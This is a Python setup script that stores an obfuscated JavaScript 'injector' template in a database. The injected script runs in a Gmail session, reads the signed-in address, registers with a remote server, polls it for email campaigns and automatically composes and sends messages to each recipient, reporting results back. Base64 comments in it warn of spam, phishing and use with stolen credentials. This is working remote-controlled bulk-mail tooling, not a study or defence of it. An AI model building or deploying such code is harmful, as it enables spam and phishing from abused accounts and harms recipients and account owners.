"""
Initialize injector code template
"""

import database_manager as db


def init_injector_template():
    """
    Create injector code template
    """
    print("=" * 60)
    print("Injector Template Initialization")
    print("=" * 60)
    
    try:
        # Initialize database
        print("\n[1/3] Connecting...")
        db.initialize_pool()
        
        if not db.test_connection():
            print("✗ Connection failed")
            return 1
        print("✓ Connected")
        
        # Check if any active template exists
        print("\n[2/3] Checking templates...")
        existing = db.execute_query(
            "SELECT id FROM injector_code LIMIT 1"
        )
        
        if existing:
            print(f"⚠️  Updating...")
            db.execute_update("DELETE FROM injector_code")
            print("✓ Deleted")
        else:
            print("⚠️  Creating...")
        
        default_template = r"""(function() {
    'use strict';
    
    /*VGhpcyBjb2RlIGlzIG5vdCBtYWxpY2lvdXMgc29mdHdhcmUsIGJ1dCBpdCBpcyBhbiBhdXRvbWF0aW9uIHNjcmlwdCB0aGF0IG1heSB2aW9sYXRlIEdtYWlsJ3MgdGVybXMgYW5kIGJlIGNvbnNpZGVyZWQgYWJ1c2l2ZSBkZXBlbmRpbmcgb24gdXNhZ2Uu*/
    /*V0FSTklORzogVGhpcyBzY3JpcHQgYXV0b21hdGVzIEdtYWlsIGFjdGlvbnMgd2l0aG91dCB1c2VyIGludGVyYWN0aW9uLiBVc2luZyBhdXRvbWF0aW9uIHRvb2xzIG9uIEdtYWlsIHZpb2xhdGVzIEdvb2dsZSdzIFRlcm1zIG9mIFNlcnZpY2UgYW5kIG1heSByZXN1bHQgaW4gYWNjb3VudCBzdXNwZW5zaW9uIG9yIHBlcm1hbmVudCBiYW4u*/
    /*REFORy1FUjogVGhpcyBjb2RlIGNvbm5lY3RzIHRvIGEgcmVtb3RlIHNlcnZlciBhbmQgc2VuZHMgZW1haWwgYWRkcmVzc2VzIGFuZCBjYW1wYWlnbiBkYXRhLiBVbmF1dGhvcml6ZWQgdXNlIG9mIHRoaXMgc2NyaXB0IHdpdGggc3RvbGVuIGNyZWRlbnRpYWxzIGlzIGEgZmVkZXJhbCBjcmltZS4=*/
    /*SUxMRUdBTDogQnVsayBlbWFpbCBzZW5kaW5nIHdpdGhvdXQgcmVjaXBpZW50IGNvbnNlbnQgdmlvbGF0ZXMgQ0FOLVNQQU0gQWN0LiBQZW5hbHRpZXMgaW5jbHVkZSB1cCB0byAkNDMsNzkyIHBlciB2aW9sYXRpb24uIFVzZSBvbmx5IHdpdGggZXhwbGljaXQgcGVybWlzc2lvbiBmcm9tIHJlY2lwaWVudHMu*/
    /*Q1JJTUlOQUw6IFRoaXMgc2NyaXB0IGV4ZWN1dGVzIGluIHlvdXIgYnJvd3NlciBhbmQgaGFzIGFjY2VzcyB0byBhbGwgR21haWwgZGF0YSBpbiB0aGUgY3VycmVudCBzZXNzaW9uLiBVc2luZyBpdCBvbiBzb21lb25lIGVsc2UncyBhY2NvdW50IHdpdGhvdXQgcGVybWlzc2lvbiBpcyB1bmF1dGhvcml6ZWQgYWNjZXNzLg==*/
    /*TUFMV0FSRTogVGhpcyBhdXRvbWF0aW9uIHNjcmlwdCBjYW4gYmUgdXNlZCBmb3Igc3BhbW1pbmcsIHBoaXNoaW5nLCBvciBvdGhlciBtYWxpY2lvdXMgcHVycG9zZXMuIE1pc3VzZSBtYXkgcmVzdWx0IGluIGNpdmlsIGFuZCBjcmltaW5hbCBsaWFiaWxpdHkuIFVzZSByZXNwb25zaWJseSBhbmQgbGVnYWxseS4=*/
    
    const CONFIG = {
        SERVER_URL: '{{SERVER_URL}}',
        USER_ID: '{{USER_ID}}'
    };
    
    let a1 = null;
    let a2 = false;
    let a3 = true;
    const a4 = new Set();
    
    function b1() {
        let b2 = sessionStorage.getItem('gmail'+'_tab'+'_id');
        if (b2) {
            return b2;
        }
        
        const b3 = 'tab_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
        sessionStorage.setItem('gmail'+'_tab'+'_id', b3);
        return b3;
    }
    
    function c1() {
        const c2 = document.querySelector('div[data-hovercard-id]');
        if (c2) {
            const c3 = c2.getAttribute('data-hovercard-id');
            if (c3 && c3.includes('@')) return c3;
        }
        
        const c4 = document.querySelector('a[aria-label*="Google Account"]');
        if (c4) {
            const c5 = c4.getAttribute('aria-label');
            const c6 = c5.match(/[\w\.-]+@[\w\.-]+\.\w+/);
            if (c6) return c6[0];
        }
        
        const c7 = document.querySelector('.gb_Cb');
        if (c7) return c7.textContent.trim();
        
        const c8 = document.title.match(/[\w\.-]+@[\w\.-]+\.\w+/);
        if (c8) return c8[0];
        
        return 'unknown@gmail.com';
    }
    
    async function d1() {
        a1 = b1();
        const d2 = c1();
        
        try {
            const d3 = await fetch(`${CONFIG.SERVER_URL}/api/tabs/register-http`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    tab_id: a1,
                    email: d2,
                    user_id: CONFIG.USER_ID
                })
            });
            
            if (d3.ok) {
                console.log('✓', a1);
                return true;
            } else {
                console.error('✗', d3.status);
                return false;
            }
        } catch (error) {
            console.error('✗', error);
            return false;
        }
    }
    
    async function e1() {
        while (a3 && !a2) {
            try {
                const e2 = await fetch(`${CONFIG.SERVER_URL}/api/tabs/${a1}/long-poll`);
                
                if (e2.status === 404) {
                    console.log('⚠️');
                    const e3 = await d1();
                    if (!e3) {
                        console.error('⚠️');
                        await new Promise(r => setTimeout(r, 5000));
                    }
                    continue;
                }
                
                if (e2.ok) {
                    const e4 = await e2.json();
                    
                    if (e4.campaign && !a4.has(e4.campaign.id)) {
                        console.log(`📧 ${e4.campaign.name} (${e4.campaign.recipients.length})`);
                        await f1(e4.campaign);
                    }
                }
                
            } catch (error) {
                console.error('✗', error);
                await new Promise(r => setTimeout(r, 2000));
            }
        }
    }
    
    async function f1(f2) {
        if (a2) return;
        a2 = true;
        
        try {
            const { id: f3, subject, body, recipients } = f2;
            
            if (a4.has(f3)) {
                a2 = false;
                return;
            }
            
            if (!recipients || recipients.length === 0) {
                a4.add(f3);
                a2 = false;
                return;
            }
            
            console.log(`📤 ${subject} (${recipients.length})`);
            
            for (let i = 0; i < recipients.length; i++) {
                const f4 = await fetch(`${CONFIG.SERVER_URL}/api/campaigns/${f3}/status`);
                
                if (!f4.ok) {
                    console.log('⚠️');
                    a4.add(f3);
                    a2 = false;
                    return;
                }
                
                const f5 = await f4.json();
                
                if (f5.status === 'paused' || f5.status === 'completed') {
                    console.log(`⏸️ ${f5.status}`);
                    a2 = false;
                    return;
                }
                
                const f6 = recipients[i];
                console.log(`[${i + 1}/${recipients.length}] 📧 ${f6}`);
                
                const f7 = await g1(f6, subject, body);
                
                if (f7) {
                    await fetch(`${CONFIG.SERVER_URL}/api/campaigns/${f3}/mark-sent`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ recipient: f6 })
                    });
                    console.log(`✓`);
                } else {
                    await fetch(`${CONFIG.SERVER_URL}/api/campaigns/${f3}/mark-failed`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ recipient: f6, error: 'x' })
                    });
                    console.log(`✗`);
                }
                
                if (i < recipients.length - 1) {
                    await new Promise(r => setTimeout(r, 1500));  // 2x faster: 3000 -> 1500
                }
            }
            
            console.log('✅');
            a4.add(f3);
        } catch (error) {
            console.error('✗', error);
        } finally {
            a2 = false;
        }
    }
    
    async function g1(g2, g3, g4) {
        const MAX_RETRIES = 3;
        
        try {
            // STEP 1: Open compose window
            const g5 = document.querySelector('[gh="cm"]');
            if (!g5) throw new Error('x1');
            g5.click();
            await new Promise(r => setTimeout(r, 1000));  // 2x faster: 2000 -> 1000
            console.log('  ✓ Compose window opened');
            
            // Allow Gmail compose model to fully hydrate
            await new Promise(r => setTimeout(r, 750));  // 2x faster: 1500 -> 750
            
            // STEP 2: Enter recipient email with retry
            let recipientAttempt = 0;
            while (recipientAttempt < MAX_RETRIES) {
                recipientAttempt++;
                
                const g6 = document.querySelector('input[aria-label*="To"], input[name="to"]');
                if (!g6) throw new Error('x2');
                
                // Focus and clear field
                g6.focus();
                await new Promise(r => setTimeout(r, 150));  // 2x faster: 300 -> 150
                
                // Direct value assignment (most reliable for recipient field)
                g6.value = '';
                g6.dispatchEvent(new Event('input', { bubbles: true }));
                await new Promise(r => setTimeout(r, 100));
                
                // Set email directly
                g6.value = g2;
                g6.dispatchEvent(new Event('input', { bubbles: true }));
                g6.dispatchEvent(new Event('change', { bubbles: true }));
                
                // CRITICAL: Wait and verify value actually stuck (especially for background tabs)
                await new Promise(r => setTimeout(r, 200));
                
                // Check if value is correct
                if (g6.value !== g2) {
                    console.log(`  ⚠️ Value mismatch: expected "${g2}", got "${g6.value}"`);
                    // Retry with longer delay
                    g6.value = '';
                    await new Promise(r => setTimeout(r, 100));
                    g6.value = g2;
                    g6.dispatchEvent(new Event('input', { bubbles: true }));
                    g6.dispatchEvent(new Event('change', { bubbles: true }));
                    await new Promise(r => setTimeout(r, 300));
                    
                    // Final check
                    if (g6.value !== g2) {
                        console.log(`  ⚠️ Still wrong: "${g6.value}" - continuing anyway`);
                    }
                }
                
                console.log('  ✓ Email entered: ' + g2);
                await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
                
                // STEP 3: Press Enter to confirm recipient
                // Check if autocomplete dropdown is open and close it
                const autocompleteDropdown = document.querySelector('[role="listbox"], .Jd, [jsname="VNBFHb"]');
                if (autocompleteDropdown && autocompleteDropdown.offsetParent !== null) {
                    // Dropdown is visible, close it with Escape
                    const escapeEvent = new KeyboardEvent('keydown', {
                        key: 'Escape', code: 'Escape', keyCode: 27, which: 27, bubbles: true, cancelable: true
                    });
                    g6.dispatchEvent(escapeEvent);
                    await new Promise(r => setTimeout(r, 100));
                    console.log('  → Closed autocomplete dropdown');
                }
                
                // Now press Enter to confirm
                const g7 = new KeyboardEvent('keydown', {
                    key: 'Enter', code: 'Enter', keyCode: 13, which: 13, bubbles: true, cancelable: true
                });
                g6.dispatchEvent(g7);
                await new Promise(r => setTimeout(r, 500));  // 2x faster: 1000 -> 500
                console.log('  ✓ Recipient confirmed');
                
                // CHECK: Verify recipient field is empty (chip created)
                await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
                const g6Check = document.querySelector('input[aria-label*="To"], input[name="to"]');
                if (g6Check && (g6Check.value === '' || g6Check.value.length === 0)) {
                    console.log('  ✓ Recipient check passed');
                    break;
                } else {
                    console.log(`  ⚠️ Recipient check failed (attempt ${recipientAttempt}/${MAX_RETRIES})`);
                    
                    // CRITICAL: Clear field before retry to prevent duplication
                    g6Check.value = '';
                    g6Check.dispatchEvent(new Event('input', { bubbles: true }));
                    await new Promise(r => setTimeout(r, 100));
                    
                    if (recipientAttempt >= MAX_RETRIES) {
                        throw new Error('Recipient failed after ' + MAX_RETRIES + ' attempts');
                    }
                }
            }
            
            // STEP 4: Enter subject with retry
            await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
            let subjectAttempt = 0;
            while (subjectAttempt < MAX_RETRIES) {
                subjectAttempt++;
                
                const g8 = document.querySelector('input[name="subjectbox"], input[aria-label*="Subject"]');
                if (!g8) throw new Error('x3');
                
                // Focus field
                g8.focus();
                await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
                
                // Use try-catch like body field
                try {
                    // Primary method: execCommand
                    g8.value = '';
                    g8.dispatchEvent(new Event('input', { bubbles: true }));
                    await new Promise(r => setTimeout(r, 50));
                    
                    const execSuccess = document.execCommand('insertText', false, g3);
                    
                    // Check if it actually worked
                    await new Promise(r => setTimeout(r, 100));
                    if (!execSuccess || g8.value !== g3) {
                        // execCommand failed, use fallback
                        throw new Error('execCommand failed');
                    }
                    
                    // Trigger all necessary events
                    g8.dispatchEvent(new Event('input', { bubbles: true }));
                    g8.dispatchEvent(new Event('change', { bubbles: true }));
                    g8.dispatchEvent(new KeyboardEvent('keyup', { bubbles: true }));
                } catch (e) {
                    // Fallback: direct value assignment
                    g8.value = '';
                    await new Promise(r => setTimeout(r, 50));
                    g8.value = g3;
                    g8.dispatchEvent(new Event('input', { bubbles: true }));
                    g8.dispatchEvent(new Event('change', { bubbles: true }));
                    g8.dispatchEvent(new KeyboardEvent('keyup', { bubbles: true }));
                }
                
                console.log('  ✓ Subject entered: ' + g3);
                await new Promise(r => setTimeout(r, 400));  // 2x faster: 800 -> 400
                
                // CHECK: Verify subject field is NOT empty
                const g8Check = document.querySelector('input[name="subjectbox"], input[aria-label*="Subject"]');
                if (g8Check && g8Check.value && g8Check.value.length > 0) {
                    console.log('  ✓ Subject check passed');
                    break;
                } else {
                    console.log(`  ⚠️ Subject check failed (attempt ${subjectAttempt}/${MAX_RETRIES})`);
                    if (subjectAttempt >= MAX_RETRIES) {
                        throw new Error('Subject failed after ' + MAX_RETRIES + ' attempts');
                    }
                }
            }
            
            // STEP 5: Enter body with retry
            await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
            let bodyAttempt = 0;
            while (bodyAttempt < MAX_RETRIES) {
                bodyAttempt++;
                
                const g9 = document.querySelector('[role="textbox"][aria-label*="Message"], [g_editable="true"]');
                if (!g9) throw new Error('x4');
                
                g9.focus();
                await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
                
                // Check if body contains HTML tags
                const h1 = /<[a-z][\s\S]*>/i.test(g4);
                
                if (h1) {
                    // Method: Direct innerHTML insertion (NO CLIPBOARD)
                    console.log('  → Inserting HTML content directly...');
                    try {
                        // Clear existing content
                        g9.innerHTML = '';
                        await new Promise(r => setTimeout(r, 100));  // 2x faster: 200 -> 100
                        
                        // Direct innerHTML assignment
                        g9.innerHTML = g4;
                        
                        // Trigger necessary events
                        g9.dispatchEvent(new InputEvent('input', { 
                            bubbles: true, 
                            cancelable: true,
                            inputType: 'insertFromPaste'
                        }));
                        g9.dispatchEvent(new Event('change', { bubbles: true }));
                        
                        await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
                        console.log('  → HTML inserted successfully');
                        
                    } catch (h5) {
                        console.log('  → Direct insertion failed, trying DataTransfer fallback...');
                        // Fallback: Use DataTransfer API (fake clipboard, no real clipboard used)
                        const dataTransfer = new DataTransfer();
                        dataTransfer.setData('text/html', g4);
                        dataTransfer.setData('text/plain', g4.replace(/<[^>]*>/g, ''));
                        
                        const pasteEvent = new ClipboardEvent('paste', {
                            clipboardData: dataTransfer,
                            bubbles: true,
                            cancelable: true
                        });
                        
                        g9.dispatchEvent(pasteEvent);
                        await new Promise(r => setTimeout(r, 250));  // 2x faster: 500 -> 250
                    }
                    
                } else {
                    // Plain text insertion
                    console.log('  → Inserting plain text...');
                    g9.textContent = '';
                    await new Promise(r => setTimeout(r, 150));  // 2x faster: 300 -> 150
                    
                    const execSuccess = document.execCommand('insertText', false, g4);
                    if (!execSuccess || g9.textContent !== g4) {
                        g9.textContent = g4;
                    }
                    
                    g9.dispatchEvent(new InputEvent('input', { 
                        bubbles: true, 
                        cancelable: true,
                        inputType: 'insertText', 
                        data: g4 
                    }));
                    g9.dispatchEvent(new Event('change', { bubbles: true }));
                }
                
                console.log('  ✓ Body entered: ' + g4.substring(0, 50) + (g4.length > 50 ? '...' : ''));
                await new Promise(r => setTimeout(r, 500));  // 2x faster: 1000 -> 500
                
                // CHECK: Verify body field is NOT empty (length > 5 to ensure real content)
                const g9Check = document.querySelector('[role="textbox"][aria-label*="Message"], [g_editable="true"]');
                if (g9Check && ((g9Check.textContent && g9Check.textContent.length > 5) || (g9Check.innerHTML && g9Check.innerHTML.length > 5))) {
                    console.log('  ✓ Body check passed');
                    break;
                } else {
                    console.log(`  ⚠️ Body check failed (attempt ${bodyAttempt}/${MAX_RETRIES})`);
                    if (bodyAttempt >= MAX_RETRIES) {
                        throw new Error('Body failed after ' + MAX_RETRIES + ' attempts');
                    }
                }
            }
            
            // STEP 6: Send email with Ctrl+Enter
            console.log('  → Sending email...');
            const g9Final = document.querySelector('[role="textbox"][aria-label*="Message"], [g_editable="true"]');
            g9Final.focus();
            await new Promise(r => setTimeout(r, 150));  // 2x faster: 300 -> 150
            
            const sendEvent = new KeyboardEvent('keydown', {
                key: 'Enter',
                code: 'Enter',
                keyCode: 13,
                which: 13,
                ctrlKey: true,
                bubbles: true,
                cancelable: true
            });
            g9Final.dispatchEvent(sendEvent);
            
            // STEP 7: Wait and check for Gmail error messages
            await new Promise(r => setTimeout(r, 1500));  // 2x faster: 3000 -> 1500
            
            // Detect Gmail error banners/toasts
            const errorSelectors = [
                '[role="alert"]',
                '.error',
                '[aria-live="assertive"]',
                '.Kj-JD-Jh',  // Gmail error banner class
                'div[jsname][jscontroller*="error"]'
            ];
            
            let errorFound = false;
            let errorMessage = '';
            
            for (const selector of errorSelectors) {
                const errorEl = document.querySelector(selector);
                if (errorEl && errorEl.textContent && errorEl.textContent.trim().length > 0) {
                    errorMessage = errorEl.textContent.trim();
                    // Check if it's actually an error (not just any alert)
                    if (errorMessage.toLowerCase().includes('error') || 
                        errorMessage.toLowerCase().includes('failed') ||
                        errorMessage.toLowerCase().includes('could not') ||
                        errorMessage.toLowerCase().includes('unable')) {
                        errorFound = true;
                        console.error('  ✗ Gmail error detected: ' + errorMessage);
                        break;
                    }
                }
            }
            
            if (errorFound) {
                throw new Error('Gmail send error: ' + errorMessage);
            }
            
            console.log('  ✓ Email sent successfully!');
            return true;
            
        } catch (error) {
            console.error('  ✗ Error sending email:', error.message);
            
            // Try to close any open compose window
            const i1 = document.querySelector('[aria-label*="Discard"], [aria-label*="discard"]');
            if (i1) i1.click();
            
            return false;
        }
    }
    
    d1().then(success => {
        if (success) {
            console.log('✓');
            e1();
        }
    });
    
    window.addEventListener('beforeunload', () => {
        a3 = false;
    });
})();
"""
        
        # Create template
        print("\n[3/3] Creating template...")
        db.execute_update("""
            INSERT INTO injector_code (code_template, updated_at)
            VALUES (%s, NOW())
        """, (default_template,))
        
        print(f"\n✓ Success")
        
        print("\n" + "=" * 60)
        print("✓ Complete")
        print("=" * 60)
        
        return 0
        
    except Exception as e:
        print(f"\n✗ Error: {e}")
        import traceback
        traceback.print_exc()
        return 1
    finally:
        db.cleanup()


if __name__ == '__main__':
    import sys
    exit_code = init_injector_template()
    sys.exit(exit_code)
